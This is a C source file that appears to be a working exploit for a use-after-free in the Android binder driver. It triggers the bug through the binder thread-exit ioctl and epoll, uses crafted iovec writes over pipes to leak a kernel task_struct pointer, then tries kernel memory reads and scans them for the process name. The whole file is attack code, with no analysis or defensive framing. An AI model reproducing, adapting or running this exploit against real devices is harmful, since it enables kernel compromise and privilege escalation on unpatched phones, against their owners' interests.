#define _GNU_SOURCE
#include <time.h>
#include <sys/wait.h>
#include <sys/uio.h>
#include <fcntl.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <errno.h>
#include <sched.h>
#include <signal.h>
#define BINDER_THREAD_EXIT 0x40046208ul
#define BINDER_SET_MAX_THREADS 0x40046205ul
#define BINDER_THREAD_SZ 0x134
#define WAITQUEUE_OFFSET 0x50
#define IOVEC_ARRAY_SZ (BINDER_THREAD_SZ/8)
#define IOVEC_INDX_FOR_WQ (WAITQUEUE_OFFSET/8)
#define PAGE 0x1000ul
static void pin_cpu(int c){unsigned long m=1UL<<c;syscall(__NR_sched_setaffinity,0,sizeof(m),&m);}
static int isKernelPointer(unsigned long p){return p>=0xc0008000ul&&p<0xf0000000ul;}
static int wait_pipe_bytes(int rfd,int exp){for(int i=0;i<10000;i++){int a=0;
    if(ioctl(rfd,FIONREAD,&a)==0&&a==exp){usleep(20000);if(ioctl(rfd,FIONREAD,&a)==0&&a==exp)return 0;}usleep(1000);}return -1;}
static int leak_phase1(unsigned long*task_out){
    pin_cpu(0);
    int binder_fd=open("/dev/binder",O_RDONLY);if(binder_fd<0)return 0;
    int epfd=epoll_create(1000);struct epoll_event event={.events=EPOLLIN};
    int mt=2;ioctl(binder_fd,BINDER_SET_MAX_THREADS,&mt);
    epoll_ctl(epfd,EPOLL_CTL_ADD,binder_fd,&event);
    unsigned long pipeCapacity=2*PAGE,preUafBytes=1,paddingSize=pipeCapacity-preUafBytes;
    unsigned long minimumLeak=BINDER_THREAD_SZ-(WAITQUEUE_OFFSET+4),leakLen=preUafBytes+minimumLeak;
    char*dummy=calloc(1,PAGE);
    struct iovec iov[IOVEC_ARRAY_SZ];memset(iov,0,sizeof(iov));
    iov[8].iov_base=dummy;iov[8].iov_len=PAGE;
    iov[9].iov_base=dummy;iov[9].iov_len=paddingSize-PAGE;
    iov[10].iov_base=NULL;iov[10].iov_len=0;
    iov[11].iov_base=dummy;iov[11].iov_len=leakLen;
    int pipefd[2];pipe(pipefd);fcntl(pipefd[0],F_SETPIPE_SZ,pipeCapacity);fcntl(pipefd[1],F_SETPIPE_SZ,pipeCapacity);
    int leakPipe[2];pipe(leakPipe);
    pid_t child=fork();
    if(child==0){pin_cpu(0);prctl(PR_SET_PDEATHSIG,9);close(pipefd[1]);close(leakPipe[0]);
        alarm(8);if(wait_pipe_bytes(pipefd[0],(int)pipeCapacity)!=0)_exit(2);
        epoll_ctl(epfd,EPOLL_CTL_DEL,binder_fd,&event);
        unsigned long readSz=pipeCapacity+leakLen;unsigned char*buf=malloc(readSz);
        ssize_t got=read(pipefd[0],buf,readSz);unsigned long task=0;
        if(got>(ssize_t)pipeCapacity){unsigned char*k=buf+pipeCapacity;unsigned long kl=got-pipeCapacity;
            unsigned long to=(BINDER_THREAD_SZ-4)-(WAITQUEUE_OFFSET+4)-preUafBytes;
            if(kl>=to+4)memcpy(&task,k+to,4);}
        write(leakPipe[1],&task,4);
        char d[PAGE];while(read(pipefd[0],d,PAGE)>0){}
        close(pipefd[0]);close(leakPipe[1]);free(buf);_exit(0);}
    close(pipefd[0]);close(leakPipe[1]);
    ioctl(binder_fd,BINDER_THREAD_EXIT,NULL);
    alarm(8);writev(pipefd[1],iov,IOVEC_ARRAY_SZ);alarm(0);
    close(pipefd[1]);unsigned long task=0;read(leakPipe[0],&task,4);close(leakPipe[0]);
    int st;wait(&st);close(binder_fd);close(epfd);free(dummy);
    *task_out=task;return isKernelPointer(task);
}
static void kernel_read(unsigned long kaddr,void*buf,unsigned long len){
    int p[2];pipe(p);
    ssize_t w=write(p[1],(void*)kaddr,len);
    ssize_t r=read(p[0],buf,len);
    fprintf(stderr,"  kr(0x%08lx,%lu): write=%zd read=%zd errno=%d\n",kaddr,len,w,r,errno);
    close(p[0]);close(p[1]);
}
int main(void){setvbuf(stderr,NULL,_IONBF,0);signal(SIGPIPE,SIG_IGN);
    unsigned long task=0;int ok=0;
    for(int i=0;i<6&&!ok;i++){ok=leak_phase1(&task);fprintf(stderr,"phase1 try%d task=0x%08lx %s\n",i+1,task,ok?"OK":"fail");if(!ok)sleep(1);}
    if(!ok){fprintf(stderr,"no leak\n");return 1;}
    fprintf(stderr,"my pid=%d\n",getpid());
    unsigned char buf[256];memset(buf,0,sizeof(buf));
    kernel_read(task,buf,256);
    // task_struct->comm is near the end; scan for our pid as a 4-byte int and printable comm
    fprintf(stderr,"  first 64 bytes:");for(int i=0;i<64;i++)fprintf(stderr," %02x",buf[i]);fprintf(stderr,"\n");
    // look for comm string (printable) anywhere
    for(int off=0;off<256-16;off++){int printable=1;for(int j=0;j<16;j++){char c=buf[off+j];if(c==0)break;if(c<32||c>126){printable=0;break;}}
        if(printable&&buf[off]!=0){fprintf(stderr,"  comm@0x%x: %.16s\n",off,buf+off);}}
    return 0;}